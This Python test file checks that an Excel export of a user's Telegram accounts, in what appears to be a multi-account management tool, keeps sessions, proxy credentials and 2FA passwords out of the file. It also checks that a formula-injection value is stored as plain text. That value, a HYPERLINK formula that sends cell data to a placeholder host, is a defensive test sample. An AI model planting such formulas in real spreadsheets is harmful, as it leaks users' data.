"""«📤 Выгрузить список» — Excel с русскими колонками, без секретов.

Было: кнопка отдавала JSON с английскими ключами (`acc_status`, `has_proxy`),
который владелец не может ни прочитать, ни открыть в таблице. Эталон
(TeleRaptor, «Выгрузка информации об аккаунтах») выгружает в Excel.

Настоящие: Postgres, маршрут, шифрование сессии/прокси/2FA в базе, сборка
.xlsx и её чтение openpyxl. Проверяется и то, чего в файле быть не должно:
строки сессии, пароля прокси, пароля 2FA, чужих аккаунтов, исполняемых формул.
"""
from __future__ import annotations

import io
import os
from datetime import datetime, timezone
from urllib.parse import urlsplit

import asyncpg
import pytest
from aiohttp import web
from aiohttp.test_utils import TestClient, TestServer
from openpyxl import load_workbook

from services import account_export_xlsx as ax
from services import mini_app_accounts, mini_app_api
from services.mini_app_auth import make_token

OWNER, STRANGER = 9719101, 9719102
KEY = "synthetic-accounts-xlsx-key"
SESSION = "1SYNTHETIC-SESSION-STRING-THAT-MUST-NOT-LEAK"
PROXY = "socks5://px-login:px-SECRET@203.0.113.7:1080"


def _sheet(data: bytes):
    ws = load_workbook(io.BytesIO(data)).active
    rows = [[c.value for c in r] for r in ws.iter_rows()]
    return ws, rows


def test_formula_from_telegram_is_written_as_text():
    """Имя аккаунта пишет кто угодно; формула в ячейке выполнилась бы у владельца."""
    evil = '=HYPERLINK("http://x.example/?"&A2,"нажми")'
    data = ax.build_workbook([{"id": 1, "first_name": evil, "username": "+cmd",
                               "is_active": True, "acc_status": "active"}])
    ws, rows = _sheet(data)
    assert rows[1][2] == evil and ws.cell(row=2, column=3).data_type == "s"
    assert rows[0][0] == "№ в Infragram" and len(rows[0]) == len(ax.COLUMNS)


def test_proxy_address_never_carries_credentials():
    assert ax.proxy_address(PROXY) == "203.0.113.7:1080"
    assert ax.proxy_address("1.2.3.4:8080:user:pass") == "1.2.3.4:8080"
    assert ax.proxy_address("mtproto://dd00112233445566778899aabbccddeeff@5.6.7.8:443") == "5.6.7.8:443"
    assert ax.proxy_address("garbage") == "" and ax.proxy_address(None) == ""


@pytest.mark.asyncio
async def test_export_route_gives_a_readable_file_without_secrets(monkeypatch):
    dsn = os.getenv("INFRAGRAM_TEST_DSN")
    if not dsn:
        pytest.skip("requires disposable PostgreSQL")
    assert urlsplit(dsn).hostname in {"127.0.0.1", "localhost", "::1"}
    from services import owner_sessions as osess
    from services.token_vault import encrypt_token, proxy_fingerprint
    monkeypatch.setattr(mini_app_api, "_bot_token", lambda: KEY)
    alerts = []
    # setup_routes берёт его из mini_app_api при сборке маршрутов.
    monkeypatch.setattr(mini_app_api, "alert_owner_drain",
                        lambda pool, uid, kind, detail=None: alerts.append((uid, kind, detail)))

    async with asyncpg.create_pool(dsn, min_size=1, max_size=3) as pool:
        async def _clean():
            for t in ("tg_accounts", "user_proxies", "owner_guard", "owner_sessions"):
                await pool.execute(f"DELETE FROM {t} WHERE owner_id = ANY($1::bigint[])",
                                   [OWNER, STRANGER])
        await _clean()
        try:
            pid = await pool.fetchval(
                "INSERT INTO user_proxies(owner_id, proxy_url, proxy_type, proxy_fp, geo_country) "
                "VALUES($1, $2, 'socks5', $3, 'DE') RETURNING id",
                OWNER, encrypt_token(PROXY), proxy_fingerprint(PROXY))
            await pool.execute(
                "INSERT INTO tg_accounts(owner_id, phone, session_str, tg_user_id, first_name,"
                " username, is_active, acc_status, proxy_id, tags, twofa_on, twofa_enc,"
                " device_model, system_version, app_version, lang_code, trust_score, added_at)"
                " VALUES($1, '+380501110001', $2, 7101, 'Ира', 'ira_acc', TRUE, 'active', $3,"
                " ARRAY['Для инвайта'], TRUE, $4, 'Pixel 7', 'Android 14', '11.5.3', 'ru',"
                " 0.87, $5)",
                OWNER, encrypt_token(SESSION), pid, encrypt_token("2fa-SECRET"),
                datetime(2026, 12, 1, 9, 30, tzinfo=timezone.utc))
            await pool.execute(
                "INSERT INTO tg_accounts(owner_id, phone, session_str, is_active, acc_status)"
                " VALUES($1, '+380501110002', $2, FALSE, 'banned')",
                OWNER, encrypt_token(SESSION))
            await pool.execute(
                "INSERT INTO tg_accounts(owner_id, phone, session_str, is_active)"
                " VALUES($1, '+380509999999', $2, TRUE)", STRANGER, encrypt_token(SESSION))

            app = web.Application()
            mini_app_accounts.setup_routes(app, pool)
            async with TestClient(TestServer(app)) as c:
                async with c.get("/api/miniapp/accounts/export_xlsx") as r:
                    assert r.status == 401
                hdr = {"Authorization": f"Bearer {make_token(OWNER, KEY)}"}
                async with c.get("/api/miniapp/accounts/export_xlsx", headers=hdr) as r:
                    assert r.status == 200, await r.text()
                    assert "spreadsheetml" in r.headers["Content-Type"]
                    data = await r.read()

                # С настроенным кодом Infragram выгрузка без подтверждения — отказ.
                from services import owner_guard as og
                assert (await og.set_pin(pool, OWNER, "4821"))["ok"]
                sid = await osess.open_session(pool, OWNER, "telegram", {
                    "ua": "x", "fp": osess.device_fp("x"), "label": "x",
                    "ip": "198.51.100.1", "country": "UA"}, notify=False)
                hdr2 = {"Authorization": f"Bearer {make_token(OWNER, KEY, sid=sid)}"}
                async with c.get("/api/miniapp/accounts/export_xlsx", headers=hdr2) as r:
                    assert r.status == 403 and (await r.json())["need_pin"]
        finally:
            await _clean()

    raw = data.decode("latin-1")
    for secret in ("SYNTHETIC-SESSION", "px-SECRET", "px-login", "2fa-SECRET"):
        assert secret not in raw          # и в сжатом виде проверим по ячейкам ниже
    _, rows = _sheet(data)
    head, body = rows[0], rows[1:]
    flat = " ".join(str(v) for row in rows for v in row if v is not None)
    for secret in ("SYNTHETIC-SESSION", "px-SECRET", "px-login", "2fa-SECRET", "+380509999999"):
        assert secret not in flat
    assert [r[1] for r in body] == ["+380501110001", "+380501110002"]
    ira = dict(zip(head, body[0]))
    assert ira["Прокси"] == "203.0.113.7:1080" and ira["Страна прокси"] == "DE"
    assert ira["Роли"] == "Для инвайта" and ira["Username"] == "@ira_acc"
    assert ira["Пароль 2FA сохранён"] == "да" and ira["2FA на аккаунте"] == "да"
    assert ira["Устройство"] == "Pixel 7" and ira["Доверие, %"] == 87
    assert ira["Добавлен (UTC)"] == "01.12.2026 09:30" and ira["Включён"] == "да"
    banned = dict(zip(head, body[1]))
    assert banned["Состояние"] == "Потерян" and banned["Включён"] == "нет"
    assert banned["Статус в Telegram"] and banned["Статус в Telegram"] != "banned"
    assert alerts == [(OWNER, "accounts_export", "2 акк., Excel")]
